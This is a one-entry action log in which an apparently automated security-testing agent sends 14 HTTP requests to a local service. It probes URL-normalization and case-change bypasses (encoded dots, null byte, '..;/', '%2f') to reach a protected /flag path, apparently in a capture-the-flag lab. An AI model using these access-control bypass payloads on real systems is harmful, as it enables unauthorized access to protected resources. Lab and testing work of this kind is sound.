# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量测试路径规范化与大小写绕过","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":260,"max-requests":14,"packet":"GET {{params(p)}} HTTP/1.1\r\nHost: 127.0.0.1:32963\r\nUser-Agent: curl/7.64.0\r\n\r\n","timeout":10,"variables":{"p":["/flag","//flag","/./flag","/%2e/flag","/FLAG","/flag/","/flag%00","/flag%0a","/flag%20","/flag..;/","/%2fflag","/flag/.","/flag?x=1","/./%66lag"]}},"identifier":"bypass_path_variants"}
```

